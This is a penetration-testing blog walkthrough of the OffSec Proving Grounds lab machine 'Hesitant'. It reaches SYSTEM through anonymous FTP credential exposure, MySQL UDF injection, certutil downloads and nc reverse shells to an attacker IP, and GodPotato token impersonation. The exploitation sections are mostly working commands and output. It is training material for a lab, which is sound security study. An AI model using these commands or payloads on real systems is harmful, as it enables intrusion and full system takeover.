---
layout: post
title: "Offsec Proving Grounds - Hesitant Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-12-01
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, windows, ftp-anon, credential-exposure, mysql, udf-injection, seimpersonateprivilege, godpotato, privesc]
img: ":2025-12-01-hesitant/thumbnail.png"
image_viewer_on: false
image_lazy_loader_on: false
---

# Hesitant — Proving Grounds

**IP:** 192.168.138.111
**OS:** Windows 10 / Server 2019 Build 19042
**Stack:** XAMPP / MariaDB 10.4.22 / FTP / MySQL UDF
**Vulnerability chain:** FTP anonymous login → database credentials in PHP file → MySQL ALL PRIVILEGES +
writable plugin dir → UDF RCE → shell as wolter → SeImpersonatePrivilege → GodPotato → SYSTEM

______________________________________________________________________

## 1. Overview

Hesitant is a standalone Windows box built around a classic XAMPP misconfiguration — a development database credential
left in a PHP file on an anonymous FTP share. That single slip cascades into full RCE: the `test` MySQL user holds ALL
PRIVILEGES with no file-write restriction, which lets me load a malicious DLL into MariaDB's plugin directory and
register a shell-execution function. The resulting service account shell carries SeImpersonatePrivilege, and GodPotato
converts that into a SYSTEM token in one step.

______________________________________________________________________

## 2. Reconnaissance

### 2.1 Port Scan

I used Rustscan to identify open ports, then passed the results through Nmap for service and version detection:

```bash
rustscan -a 192.168.138.111 --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

| Port | Service   | Detail                                   |
| ---- | --------- | ---------------------------------------- |
| 21   | FTP       | Microsoft FTP — anonymous login allowed  |
| 3306 | MySQL     | MariaDB 5.5.5-10.4.22                    |
| 3389 | RDP       | Windows 10 / Server 2019 Build 19042     |
| 7680 | pando-pub | —                                        |

The port profile here tells a clear story. There is no HTTP port — no web application running on the outside. What
we do have is a publicly accessible FTP server that admits anonymous logins and a database port exposed directly to
the network. This immediately shifts attention to what that FTP server is serving and whether the database accepts
remote connections.

The absence of SMB (445) and WinRM (5985) means standard Windows enumeration paths are closed. The attack surface is
FTP and MySQL.

### 2.2 Service Enumeration

I connected to FTP anonymously to see what files were available:

```bash
ftp 192.168.138.111
# Name: anonymous
# Password: (blank)
ftp> passive
ftp> ls
```

```text
drwxr-xr-x    dbshare
```

I navigated into `dbshare` and retrieved the only file present:

```bash
ftp> cd dbshare
ftp> get connect.php
```

The contents of `connect.php`:

```php
$conn = new mysqli("localhost", "test", "removeaftertests", "mysql");
```

This is a PHP database connection file — the kind that XAMPP-based web applications use to connect to MariaDB. It
contains a plaintext MySQL username and password. The fact that it is sitting in an FTP share accessible to any
anonymous user means it was almost certainly left there by a developer who used the FTP server as a staging area and
forgot to clean up.

______________________________________________________________________

## 3. Vulnerability Identification

### FTP anonymous access exposing database credentials

The FTP server allows unauthenticated access and contains a PHP source file with a hardcoded MySQL password. This is
a straightforward **CWE-522: Insufficiently Protected Credentials** finding combined with the misconfiguration of
allowing anonymous FTP at all. On its own this is a significant information disclosure issue — combined with a
remotely accessible database, it becomes a complete foothold.

### MySQL ALL PRIVILEGES + empty `secure_file_priv` enabling UDF injection

Once I have the MySQL credentials, the question is how much damage the account can do. The `test` user holds
`ALL PRIVILEGES ON *.* WITH GRANT OPTION` — the equivalent of database superuser. More importantly, MariaDB's
`secure_file_priv` variable is empty, meaning file read and write operations via `LOAD_FILE()` and `INTO DUMPFILE`
are unrestricted. There is no path allowlist.

This combination is what makes **MySQL User-Defined Function (UDF) injection** possible. A UDF is a compiled shared
library (DLL on Windows) that MySQL loads at runtime to expose new SQL functions. If an attacker can write an
arbitrary DLL to the database's plugin directory — which `INTO DUMPFILE` allows when `secure_file_priv` is empty —
and then register a function from it with `CREATE FUNCTION`, that function executes in the context of the MySQL
service process. The `lib_mysqludf_sys` library exposes a `sys_exec` function that runs OS commands directly.

### SeImpersonatePrivilege on service account shell

The shell returned by the UDF runs under the XAMPP MySQL service account (`oscp\wolter`). Service accounts on
Windows frequently carry **SeImpersonatePrivilege**, which allows a process to impersonate any token it can obtain.
Potato-family exploits — including GodPotato — abuse this privilege by coercing a SYSTEM-level token via COM
authentication and then impersonating it to spawn a new process as `NT AUTHORITY\SYSTEM`.

______________________________________________________________________

## 4. Exploitation

### Step 1 — Verify MySQL access and enumerate privileges

With credentials from `connect.php`, I connected to MariaDB directly from Kali:

```bash
mysql -h 192.168.138.111 -u test -p'removeaftertests' --skip-ssl
```

The `--skip-ssl` flag bypasses SSL negotiation errors that can occur with older MariaDB versions when connecting
from a client that expects certificates the server has not configured.

I then confirmed the privilege level and file-write capability:

```sql
SHOW GRANTS;
-- GRANT ALL PRIVILEGES ON *.* TO `test`@`%` WITH GRANT OPTION

SHOW VARIABLES LIKE 'secure_file_priv';
-- Value: (empty)

SELECT @@plugin_dir;
-- C:\xampp\mysql\lib\plugin\
```

All three results confirmed the UDF injection path was open: superuser privileges, no file-write restriction, and a
known plugin directory to write into.

### Step 2 — Stage the UDF DLL via SMB

Metasploit ships the `lib_mysqludf_sys_64.dll` library in its data directory. I copied it locally and served it over
an SMB share using Impacket:

```bash
cp -r /usr/share/metasploit-framework/data/exploits/mysql/ .
impacket-smbserver share mysql -smb2support
```

The `-smb2support` flag is required because modern Windows versions reject SMBv1 by default. Without it, the
`LOAD_FILE` call over SMB would fail silently.

**Why serve over SMB instead of HTTP:** MySQL's `LOAD_FILE()` function reads file content directly from a path or
UNC path. SMB UNC paths (`\\host\share\file`) are natively understood by Windows, so the database service can fetch
the DLL over the network as if it were a local file — no intermediate step needed.

### Step 3 — Write the DLL into the plugin directory

From the MySQL session, I used `LOAD_FILE` with a UNC path to read the DLL from my share, then `INTO DUMPFILE` to
write it to the plugin directory:

```sql
SELECT LOAD_FILE('\\\\192.168.45.192\\share\\lib_mysqludf_sys_64.dll')
  INTO DUMPFILE 'C:\\xampp\\mysql\\lib\\plugin\\lib_mysqludf_sys_64.dll';
```

**Why it works:** `LOAD_FILE()` fetches the raw binary content of the file. `INTO DUMPFILE` writes that binary
content byte-for-byte to the specified path with no transformation. The result is an exact copy of the DLL placed
inside MariaDB's plugin directory — the location the server scans when loading shared libraries.

### Step 4 — Register the UDF and verify execution

```sql
CREATE FUNCTION sys_exec RETURNS INTEGER SONAME 'lib_mysqludf_sys_64.dll';
SELECT sys_exec('whoami');
```

```text
+-----------------+
| sys_exec('whoami') |
+-----------------+
|               0 |
+-----------------+
```

A return value of `0` from `sys_exec` indicates the OS command ran and exited successfully. The function does not
return command output — it only returns the exit code. What this tells us is that execution is working; we now need
to deliver a payload that calls back to us.

### Step 5 — Upload nc.exe and catch a reverse shell

I served `nc.exe` on a Python HTTP server on the attack machine, then fetched it via `certutil` through `sys_exec`:

```bash
# Attack machine:
python3 -m http.server 80
```

```sql
SELECT sys_exec('certutil -urlcache -f http://192.168.45.192/nc.exe C:\\Windows\\Temp\\nc.exe');
```

With a listener running on Kali:

```bash
nc -lvnp 443
```

I triggered the reverse shell:

```sql
SELECT sys_exec('C:\\Windows\\Temp\\nc.exe 192.168.45.192 443 -e cmd.exe');
```

```text
# Kali nc listener received connection:
C:\xampp\mysql\bin> whoami
oscp\wolter
```

I now had an interactive shell as `oscp\wolter` — the account running the MariaDB service.

I captured the local flag:

```cmd
type C:\Users\wolter\Desktop\local.txt
```

______________________________________________________________________

## 5. Privilege Escalation

### 5.1 wolter → SYSTEM (SeImpersonatePrivilege + GodPotato)

The first check after landing on any shell is always privileges:

```cmd
whoami /priv
```

```text
Privilege Name                Description                               State
============================= ========================================= ========
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
```

**Why this matters:** SeImpersonatePrivilege is the defining condition for Potato-family privilege escalation.
The privilege exists because service accounts legitimately need to impersonate client tokens when serving requests.
The attack works by creating a COM server that triggers SYSTEM-level authentication, capturing the resulting SYSTEM
token, and then using `ImpersonateLoggedOnUser` or `CreateProcessWithToken` to launch a new process under that
token.

GodPotato is the current-generation implementation of this technique, designed to work across a wide range of
Windows versions including Server 2019. I downloaded the latest release from the [GodPotato GitHub releases page](https://github.com/BeichenDream/GodPotato/releases) (`GodPotato-NET4.exe`) to my attack machine, served it on the HTTP server, then fetched it via `certutil`:

```cmd
certutil -urlcache -f http://192.168.45.192/godpotato-net4.exe C:\Windows\Temp\gp.exe
```

I started a second listener on Kali for the elevated shell:

```bash
nc -lvnp 444
```

Then executed GodPotato, pointing the `-cmd` argument at `nc.exe` for a callback:

```cmd
C:\Windows\Temp\gp.exe -cmd "C:\Windows\Temp\nc.exe 192.168.45.192 444 -e cmd.exe"
```

```text
# Kali nc listener on port 444 received connection.
```

Note: `whoami` returned blank in the SYSTEM shell — a known quirk of how GodPotato spawns the process. I used
`echo %username%` to confirm the context:

```cmd
whoami
(blank)

echo %username%
OSCP$
```

`OSCP$` is the machine account name, which confirms execution as `NT AUTHORITY\SYSTEM`. The machine account context
is what SYSTEM resolves to in this environment.

______________________________________________________________________

## 6. Proof

```cmd
hostname && whoami && type C:\Users\Administrator\Desktop\proof.txt && ipconfig
```

```text
OSCP
(blank — GodPotato shell quirk; echo %username% returns OSCP$)
8fa7d55db0bea47ff9fa7b6952b36b1b

Windows IP Configuration

Ethernet adapter Ethernet0:
   IPv4 Address. . . . . . . . . . . : 192.168.138.111
```

______________________________________________________________________

## 7. What I Learned

**What worked:**

- The UDF injection path is clean and reliable when three conditions align: superuser MySQL access, an empty
  `secure_file_priv`, and a known plugin directory. If any one of those is missing the technique fails, so checking
  all three before committing to the approach saves time.
- Serving the DLL over SMB via Impacket is the right delivery mechanism on Windows. `LOAD_FILE` over a UNC path
  feels counterintuitive the first time, but it is exactly how the Windows database process resolves network paths —
  no staging to disk on the attack box required.
- GodPotato handled this cleanly with a single command. When `whoami` came back blank, I did not assume the exploit
  failed — I checked a second way (`echo %username%`) before declaring success. That habit matters on exam boxes
  where a failed proof attempt wastes time.

**What I got stuck on:**

- The `whoami` blank output in the GodPotato shell caused a moment of confusion. The process was running as SYSTEM
  but the token context that the shell inherited did not resolve `whoami` correctly. The machine account name
  `OSCP$` appearing in `echo %username%` is the tell — on Windows, SYSTEM-level processes running under the machine
  account context display the machine name with a trailing `$`. Once I understood that, the proof capture was
  straightforward using `type` instead of relying on `whoami` for identity confirmation.
- My initial instinct was to look for a web application because XAMPP implies HTTP, but no web port was exposed
  externally. Stopping to read the port profile carefully — FTP + raw MySQL + RDP, no 80/443/8080 — reoriented
  me to the actual attack surface quickly. The lesson is not to tunnel-vision on the expected service stack; let the
  scan results direct you.

**Key takeaway:**

Anonymous FTP and a MySQL port exposed to the network are individually concerning; together with a plaintext credential
file in the FTP share and a permissive `secure_file_priv` setting, they form a complete exploitation chain that
requires no CVE, no exploit code, and no guesswork. The entire path from unauthenticated access to SYSTEM is built
from development-environment defaults that were never hardened before the box was deployed. XAMPP is explicitly a
development stack — its defaults are designed for convenience, not security — and leaving it internet-facing as-is
is the root cause of every vulnerability here.

______________________________________________________________________

## 8. References

- `lib_mysqludf_sys` — MySQL UDF library for OS command execution:
  <https://github.com/mysqludf/lib_mysqludf_sys>
- Metasploit Framework — ships `lib_mysqludf_sys_64.dll` under
  `/usr/share/metasploit-framework/data/exploits/mysql/`
- Impacket `smbserver` — SMB share for file staging:
  <https://github.com/fortra/impacket>
- GodPotato — SeImpersonatePrivilege abuse for Windows Server 2012–2022:
  <https://github.com/BeichenDream/GodPotato>
- CWE-522: Insufficiently Protected Credentials —
  <https://cwe.mitre.org/data/definitions/522.html>
- MySQL `secure_file_priv` documentation — MariaDB Knowledge Base:
  <https://mariadb.com/kb/en/server-system-variables/#secure_file_priv>
- HackTricks — MySQL UDF RCE technique reference:
  <https://book.hacktricks.xyz/network-services-pentesting/pentesting-mysql#mysql-udf-rce>
- XAMPP security notice — Apache Friends documentation:
  <https://www.apachefriends.org/faq_windows.html>
